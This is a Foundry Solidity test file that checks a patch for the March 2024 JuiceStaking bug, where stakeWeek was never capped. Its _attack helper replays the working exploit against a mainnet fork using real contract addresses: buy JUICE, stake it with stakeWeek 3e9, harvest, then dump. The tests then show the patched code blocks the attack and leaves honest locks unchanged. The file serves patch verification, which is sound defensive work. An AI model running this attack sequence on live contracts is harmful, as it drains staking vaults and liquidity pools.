// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";

// Patch verification for the JuiceStaking (Mar 2024) uncapped stakeWeek bonus.
//
// The fix (patch/fix.diff): pendingReward() counts at most MAX_STAKE_WEEK = 12 lock
// weeks when it computes the lock bonus (`_bonusWeeks(stakingWeek)`), so a position
// staked with stakeWeek = 3,000,000,000 earns the same bonus as a 12-week lock. The
// patched runtime in patch/runtime/<address>.hex is the patched source (patch/src/...)
// compiled with the on-chain contract's exact compiler settings; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM
// Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2024-03-Juice_exp --match-path test/Juice_patch.sol -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

interface IJuiceStaking {
    function stake(uint256 amount, uint256 stakeWeek) external;
    function harvest(uint256 stakeCount) external;
    function unstake(uint256 stakeCount) external;
    function pendingReward(address staker, uint256 stakeCount) external view returns (uint256, uint256);
    function mapStakingInfo(address, uint256)
        external
        view
        returns (uint256, uint256, uint256, uint256, uint256, uint256);
}

interface IRouter {
    function swapExactETHForTokensSupportingFeeOnTransferTokens(
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external payable;
    function swapExactTokensForETHSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

contract JuicePatchTest is Test {
    IERC20Like constant JUICE = IERC20Like(0xdE5d2530A877871F6f0fc240b9fCE117246DaDae);
    IERC20Like constant WETH = IERC20Like(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
    IJuiceStaking constant STAKING = IJuiceStaking(0x8584DdbD1E28bCA4bc6Fb96baFe39f850301940e);
    IRouter constant ROUTER = IRouter(0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D);
    address constant PAIR = 0xBa8381Ed6122829DaA46B0038d980d1c6e17CD7C;

    string constant PATCHED_RUNTIME = "patch/runtime/0x8584ddbd1e28bca4bc6fb96bafe39f850301940e.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 19_395_636);
        vm.label(address(STAKING), "JuiceStaking");
        vm.label(address(JUICE), "JUICE");
        vm.label(PAIR, "JUICE/WETH pair");
    }

    function _applyPatch() internal {
        vm.etch(address(STAKING), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    // --- the DeFiHackLabs attack from test/Juice_exp.sol (attacker = this contract) ---

    function _buyJuice(uint256 ethAmount) internal {
        address[] memory path = new address[](2);
        path[0] = address(WETH);
        path[1] = address(JUICE);
        ROUTER.swapExactETHForTokensSupportingFeeOnTransferTokens{value: ethAmount}(
            0, path, address(this), block.timestamp + 60
        );
    }

    function _sellJuice() internal {
        address[] memory path = new address[](2);
        path[0] = address(JUICE);
        path[1] = address(WETH);
        ROUTER.swapExactTokensForETHSupportingFeeOnTransferTokens(
            JUICE.balanceOf(address(this)), 0, path, address(this), block.timestamp + 60
        );
    }

    /// Same calls as testExploit(): buy with 0.5 ETH, stake with stakeWeek = 3e9,
    /// wait one block, harvest(0), dump the JUICE. Returns the JUICE harvest() paid.
    function _attack() internal returns (uint256 harvested) {
        _buyJuice(0.5 ether);
        JUICE.approve(address(STAKING), type(uint256).max);
        STAKING.stake(JUICE.balanceOf(address(this)), 3_000_000_000);

        vm.roll(block.number + 1);
        vm.warp(block.timestamp + 12);
        uint256 before = JUICE.balanceOf(address(this));
        STAKING.harvest(0);
        harvested = JUICE.balanceOf(address(this)) - before;

        JUICE.approve(address(ROUTER), type(uint256).max);
        _sellJuice();
    }

    /// Control: on the original code harvest() pays ~332,238 JUICE and the dump nets ~30 ETH.
    function test_vulnerable_bonusDrainsRewardVault() public {
        uint256 ethBefore = address(this).balance;
        uint256 vaultBefore = JUICE.balanceOf(address(STAKING));
        uint256 pairWethBefore = WETH.balanceOf(PAIR);

        uint256 harvested = _attack();

        emit log_named_decimal_uint("vulnerable: JUICE paid by harvest()", harvested, 18);
        emit log_named_decimal_uint("vulnerable: attacker ETH profit", address(this).balance - ethBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair WETH lost", pairWethBefore - WETH.balanceOf(PAIR), 18);
        assertGt(harvested, 300_000 ether, "harvest pays an inflated bonus");
        assertGt(address(this).balance, ethBefore + 30 ether, "attacker nets > 30 ETH");
        assertLt(JUICE.balanceOf(address(STAKING)), vaultBefore - 300_000 ether, "reward vault drained");
    }

    /// The patched contract: the same attack is paid a normal 12-week bonus and loses money.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 ethBefore = address(this).balance;
        uint256 vaultBefore = JUICE.balanceOf(address(STAKING));
        uint256 pairWethBefore = WETH.balanceOf(PAIR);

        uint256 harvested = _attack();

        emit log_named_decimal_uint("patched: JUICE paid by harvest()", harvested, 18);
        emit log_named_decimal_uint("patched: attacker ETH after - before (spent 0.5)", ethBefore - address(this).balance, 18);
        emit log_named_decimal_uint("patched: pair WETH change", WETH.balanceOf(PAIR) - pairWethBefore, 18);
        assertLt(harvested, 0.01 ether, "harvest pays only a dust reward");
        assertLt(address(this).balance, ethBefore, "attacker does not profit");
        // The vault only gains the attacker's stake and pays a dust reward.
        assertGt(JUICE.balanceOf(address(STAKING)), vaultBefore, "reward vault not drained");
        assertGe(WETH.balanceOf(PAIR), pairWethBefore, "pool WETH not drained");
    }

    /// Honest 1-12 week locks are paid exactly as before: same pending, same bonus.
    function test_patched_honestLockBonusUnchanged() public {
        _buyJuice(0.2 ether);
        uint256 amount = JUICE.balanceOf(address(this)) / 2;
        JUICE.approve(address(STAKING), type(uint256).max);
        STAKING.stake(amount, 12); // position 0: the longest lock the UI offered
        STAKING.stake(amount, 4); // position 1

        vm.roll(block.number + 7200);
        vm.warp(block.timestamp + 1 days);

        (uint256 p0, uint256 b0) = STAKING.pendingReward(address(this), 0);
        (uint256 p1, uint256 b1) = STAKING.pendingReward(address(this), 1);

        _applyPatch();
        (uint256 pp0, uint256 pb0) = STAKING.pendingReward(address(this), 0);
        (uint256 pp1, uint256 pb1) = STAKING.pendingReward(address(this), 1);
        assertEq(pp0, p0, "12-week pending unchanged");
        assertEq(pb0, b0, "12-week bonus unchanged");
        assertEq(pp1, p1, "4-week pending unchanged");
        assertEq(pb1, b1, "4-week bonus unchanged");
        assertEq(pb0, (pp0 * 11 * 9) / 100, "12-week bonus = 99% of pending");
        emit log_named_decimal_uint("patched: 12-week pending", pp0, 18);
        emit log_named_decimal_uint("patched: 12-week bonus", pb0, 18);

        uint256 before = JUICE.balanceOf(address(this));
        STAKING.harvest(0);
        assertEq(JUICE.balanceOf(address(this)) - before, pp0 + pb0, "harvest pays pending + bonus");
    }

    /// An oversized stakeWeek is paid like a 12-week lock, and a matured lock unstakes normally.
    function test_patched_oversizedWeekPaidAsTwelveAndUnstakeWorks() public {
        _applyPatch();
        _buyJuice(0.2 ether);
        uint256 amount = JUICE.balanceOf(address(this)) / 2;
        JUICE.approve(address(STAKING), type(uint256).max);
        STAKING.stake(amount, 12); // position 0
        STAKING.stake(amount, 3_000_000_000); // position 1

        vm.roll(block.number + 7200);
        vm.warp(block.timestamp + 1 days);
        (uint256 p0, uint256 b0) = STAKING.pendingReward(address(this), 0);
        (uint256 p1, uint256 b1) = STAKING.pendingReward(address(this), 1);
        assertEq(p1, p0, "same stake, same pending");
        assertEq(b1, b0, "3e9 weeks earns the 12-week bonus");

        // Unstake position 0 once its 12-week lock has ended: principal + reward come back.
        (,, uint256 endTime,,,) = STAKING.mapStakingInfo(address(this), 0);
        vm.warp(endTime);
        (uint256 pending, uint256 bonus) = STAKING.pendingReward(address(this), 0);
        uint256 before = JUICE.balanceOf(address(this));
        STAKING.unstake(0);
        assertEq(JUICE.balanceOf(address(this)) - before, amount + pending + bonus, "unstake pays principal + reward");
    }

    receive() external payable {}
}
